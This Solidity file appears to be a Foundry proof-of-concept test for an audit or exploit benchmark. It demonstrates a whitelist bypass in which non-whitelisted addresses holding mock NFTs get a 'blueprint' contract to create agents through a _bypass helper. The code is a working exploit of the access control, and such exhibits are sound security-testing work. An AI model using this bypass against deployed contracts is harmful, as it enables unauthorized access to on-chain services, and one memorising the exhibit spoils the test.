// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L14_r1 is ExhibitHarness {
    MockERC721 internal nft;

    function exploit() internal override {
        _impact("token_decimals", 18);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker1 = address(0xB0B1);
        address attacker2 = address(0xB0B2);

        assertFalse(blueprint.isWhitelistUser(attacker1), "attacker1 whitelisted");
        assertFalse(blueprint.isWhitelistUser(attacker2), "attacker2 whitelisted");

        _attack(attacker1, 101, bytes32(uint256(0x101)), "nonWhitelistedCreatesAgent1");
        _attack(attacker2, 202, bytes32(uint256(0x202)), "nonWhitelistedCreatesAgent2");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker1) != bytes32(0),
            "attacker1 agent not created"
        );
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker2) != bytes32(0),
            "attacker2 agent not created"
        );
    }

    function _attack(address attacker, uint256 tokenId, bytes32 pid, string memory label) private {
        nft.mint(attacker, tokenId);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            tokenId
        );

        vm.startPrank(attacker);
        bool ok = _bypass(label, address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "whitelist bypass failed");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
    }
}
